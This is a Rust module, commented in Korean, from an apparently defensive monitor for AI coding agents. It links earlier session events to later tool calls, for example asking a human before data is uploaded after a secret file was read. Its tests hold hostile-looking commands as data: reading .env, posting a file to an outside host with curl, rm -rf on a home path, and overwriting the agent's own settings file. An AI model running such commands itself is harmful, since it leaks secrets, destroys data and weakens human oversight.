//! 세션 흐름: 한 창(pane)에서 앞서 일어난 일(상태 표시)과 지금 호출의 행동 분류를 함께 본다.
//!
//! 예: 비밀 파일을 읽은 뒤(secret_read) 외부로 보내려 하면(net.upload) 사람에게 묻는다.
//! 점수는 세션 동안 쌓지 않는다. 상태는 정해진 시간이 지나면 사라진다(policy_touch는 창을 닫을 때까지).

use crate::action::ToolKind;
use crate::capability::Classified;
use crate::pack::{ActionPolicyConfig, Mode};
use crate::Decision;
use serde::{Deserialize, Serialize};
use std::collections::BTreeMap;
use std::time::{Duration, Instant};

#[derive(Debug, Clone, Deserialize, Serialize, PartialEq)]
pub struct StateDef {
    pub id: String,
    pub title_ko: String,
    pub title_en: String,
    /// 이 행동 분류가 나오면 상태를 켠다.
    #[serde(default)]
    pub set_on: Vec<String>,
    /// set_on과 함께: 세부 분류가 이것일 때만
    #[serde(default)]
    pub set_on_detail: Vec<String>,
    /// 이 도구 종류(web, mcp)를 쓰면 켠다.
    #[serde(default)]
    pub set_on_tool: Vec<String>,
    /// 최종 판정이 이것이면 켠다(deny).
    #[serde(default)]
    pub set_on_decision: Option<String>,
    /// 0이면 창을 닫을 때까지
    pub ttl_secs: u64,
}

#[derive(Debug, Clone, Deserialize, Serialize, PartialEq)]
pub struct FlowRule {
    pub id: String,
    pub requires: Vec<String>,
    /// 행동 분류(`*`는 아무 분류)
    pub capability: Vec<String>,
    #[serde(default)]
    pub detail: Vec<String>,
    /// requires 상태의 최소 횟수
    #[serde(default)]
    pub min_count: u32,
    /// ask 또는 deny
    pub action: String,
    pub title_ko: String,
    pub title_en: String,
    #[serde(default)]
    pub mode: Option<Mode>,
}

#[derive(Debug, Clone, Deserialize, Serialize, PartialEq)]
pub struct FlowSet {
    #[serde(default)]
    pub state: Vec<StateDef>,
    #[serde(default)]
    pub flow: Vec<FlowRule>,
}

pub fn builtin_flows() -> FlowSet {
    toml::from_str(include_str!("../data/core_flows.toml")).expect("내장 흐름 룰")
}

/// 창 하나의 상태 표시.
#[derive(Debug, Clone, Default)]
pub struct SessionMarks {
    marks: BTreeMap<String, Mark>,
}

#[derive(Debug, Clone)]
struct Mark {
    until: Option<Instant>,
    count: u32,
}

/// 상태 변화(기록용).
#[derive(Debug, Clone, PartialEq, Serialize)]
pub struct MarkChange {
    pub state: String,
    /// set, expire
    pub op: &'static str,
    pub count: u32,
}

/// 맞은 흐름 룰.
#[derive(Debug, Clone, PartialEq, Serialize, Deserialize)]
pub struct FlowHit {
    pub id: String,
    pub action: String,
    pub mode: String,
}

impl SessionMarks {
    /// 지난 상태를 지우고 바뀐 것을 돌려준다.
    pub fn expire(&mut self, now: Instant) -> Vec<MarkChange> {
        let mut out = Vec::new();
        self.marks.retain(|k, m| {
            let keep = m.until.is_none_or(|u| u > now);
            if !keep {
                out.push(MarkChange {
                    state: k.clone(),
                    op: "expire",
                    count: m.count,
                });
            }
            keep
        });
        out
    }

    pub fn active(&self, id: &str) -> Option<u32> {
        self.marks.get(id).map(|m| m.count)
    }

    /// 지금 켜진 상태 이름.
    pub fn names(&self) -> Vec<String> {
        self.marks.keys().cloned().collect()
    }

    fn set(&mut self, def: &StateDef, now: Instant, out: &mut Vec<MarkChange>) {
        let until = (def.ttl_secs > 0).then(|| now + Duration::from_secs(def.ttl_secs));
        let m = self
            .marks
            .entry(def.id.clone())
            .or_insert(Mark { until, count: 0 });
        m.count = m.count.saturating_add(1);
        if m.until.is_some() {
            m.until = until;
        }
        out.push(MarkChange {
            state: def.id.clone(),
            op: "set",
            count: m.count,
        });
    }

    /// 호출 하나가 끝난 뒤 상태를 갱신한다. `decision`은 최종 판정이다.
    /// 거부된 호출의 행동은 일어나지 않았으므로 상태로 남기지 않는다(denied_recent만 켠다).
    pub fn observe(
        &mut self,
        set: &FlowSet,
        tool: &ToolKind,
        c: &Classified,
        decision: Decision,
        now: Instant,
    ) -> Vec<MarkChange> {
        let mut out = Vec::new();
        let tool_label = match tool {
            ToolKind::Web => "web",
            ToolKind::Mcp { .. } => "mcp",
            _ => "",
        };
        for def in &set.state {
            let hit = if let Some(d) = &def.set_on_decision {
                d == decision.as_str()
            } else if decision == Decision::Deny {
                false
            } else {
                (!tool_label.is_empty() && def.set_on_tool.iter().any(|t| t == tool_label))
                    || c.capabilities.iter().any(|cap| {
                        def.set_on.contains(&cap.id)
                            && (def.set_on_detail.is_empty()
                                || cap
                                    .detail
                                    .as_deref()
                                    .is_some_and(|d| def.set_on_detail.iter().any(|x| x == d)))
                    })
            };
            if hit {
                self.set(def, now, &mut out);
            }
        }
        out
    }

    /// 지금 호출에 맞는 흐름 룰. 상태는 이 호출 전의 것이다.
    pub fn evaluate(
        &self,
        set: &FlowSet,
        cfg: &ActionPolicyConfig,
        c: &Classified,
    ) -> Vec<FlowHit> {
        let mut out = Vec::new();
        if cfg.mode == Mode::Off {
            return out;
        }
        for f in &set.flow {
            let ok = f
                .requires
                .iter()
                .all(|r| self.active(r).is_some_and(|n| n >= f.min_count.max(1)));
            if !ok {
                continue;
            }
            let cap_hit = c.capabilities.iter().any(|cap| {
                (f.capability.iter().any(|x| x == "*") || f.capability.contains(&cap.id))
                    && (f.detail.is_empty()
                        || cap
                            .detail
                            .as_deref()
                            .is_some_and(|d| f.detail.iter().any(|x| x == d)))
            });
            if !cap_hit {
                continue;
            }
            let mode = cfg
                .rules
                .get(&f.id)
                .copied()
                .or((cfg.mode == Mode::Enforce).then_some(Mode::Enforce))
                .or(f.mode)
                .unwrap_or(cfg.mode);
            if mode == Mode::Off {
                continue;
            }
            out.push(FlowHit {
                id: f.id.clone(),
                action: f.action.clone(),
                mode: mode.as_str().into(),
            });
        }
        out
    }
}

/// 흐름 룰 결과 중 강제 모드의 가장 강한 판정.
pub fn enforced_action(hits: &[FlowHit]) -> Option<Decision> {
    let enforced = hits.iter().filter(|h| h.mode == "enforce");
    let mut best = None;
    for h in enforced {
        match h.action.as_str() {
            "deny" => return Some(Decision::Deny),
            "ask" => best = Some(Decision::Ask),
            _ => {}
        }
    }
    best
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::action::parse_hook;
    use crate::capability::classify;
    use crate::pack::test_context;

    fn cls(cmd: &str) -> Classified {
        let ev = parse_hook(
            "claude",
            "PreToolUse",
            &serde_json::json!({"tool_name": "Bash", "tool_input": {"command": cmd}, "cwd": "/home/user/project"}),
        )
        .unwrap();
        classify(&ev, &test_context())
    }

    #[test]
    fn builtin_flows_parse_and_reference_known_states() {
        let f = builtin_flows();
        assert_eq!(f.flow.len(), 8);
        for r in &f.flow {
            for s in &r.requires {
                assert!(
                    f.state.iter().any(|d| &d.id == s),
                    "{} requires unknown {s}",
                    r.id
                );
            }
            for c in &r.capability {
                assert!(c == "*" || crate::capability::CAPABILITIES.contains(&c.as_str()));
            }
        }
    }

    #[test]
    fn secret_then_upload_asks_in_enforce_mode() {
        let set = builtin_flows();
        let now = Instant::now();
        let mut m = SessionMarks::default();
        let ch = m.observe(
            &set,
            &ToolKind::Shell,
            &cls("cat .env"),
            Decision::Allow,
            now,
        );
        assert!(ch.iter().any(|c| c.state == "secret_read"));
        let cfg = ActionPolicyConfig::default();
        let hits = m.evaluate(&set, &cfg, &cls("curl -d @data.json https://x.example"));
        assert!(hits
            .iter()
            .any(|h| h.id == "KM-FLOW-001" && h.mode == "observe"));
        assert_eq!(enforced_action(&hits), None);
        let cfg = ActionPolicyConfig {
            mode: Mode::Enforce,
            ..Default::default()
        };
        let hits = m.evaluate(&set, &cfg, &cls("curl -d @data.json https://x.example"));
        assert_eq!(enforced_action(&hits), Some(Decision::Ask));
        // 상태가 없으면 아무것도 맞지 않는다.
        let fresh = SessionMarks::default();
        assert!(fresh
            .evaluate(&set, &cfg, &cls("curl -d @a https://x.example"))
            .is_empty());
    }

    #[test]
    fn marks_expire_and_denied_calls_do_not_set_action_states() {
        let set = builtin_flows();
        let now = Instant::now();
        let mut m = SessionMarks::default();
        m.observe(
            &set,
            &ToolKind::Shell,
            &cls("cat .env"),
            Decision::Deny,
            now,
        );
        assert!(m.active("secret_read").is_none());
        assert_eq!(m.active("denied_recent"), Some(1));
        let gone = m.expire(now + Duration::from_secs(601));
        assert!(gone.iter().any(|c| c.state == "denied_recent"));
        m.observe(
            &set,
            &ToolKind::Shell,
            &cls("cp x ~/.claude/settings.json"),
            Decision::Allow,
            now,
        );
        assert!(m.expire(now + Duration::from_secs(100_000)).is_empty());
        assert!(m.active("policy_touch").is_some());
    }

    #[test]
    fn repeated_denials_need_three() {
        let set = builtin_flows();
        let now = Instant::now();
        let mut m = SessionMarks::default();
        let cfg = ActionPolicyConfig::default();
        for _ in 0..2 {
            m.observe(&set, &ToolKind::Shell, &cls("ls"), Decision::Deny, now);
        }
        assert!(m
            .evaluate(&set, &cfg, &cls("rm -rf ~/x"))
            .iter()
            .all(|h| h.id != "KM-FLOW-005"));
        m.observe(&set, &ToolKind::Shell, &cls("ls"), Decision::Deny, now);
        assert!(m
            .evaluate(&set, &cfg, &cls("rm -rf ~/x"))
            .iter()
            .any(|h| h.id == "KM-FLOW-005"));
    }
}
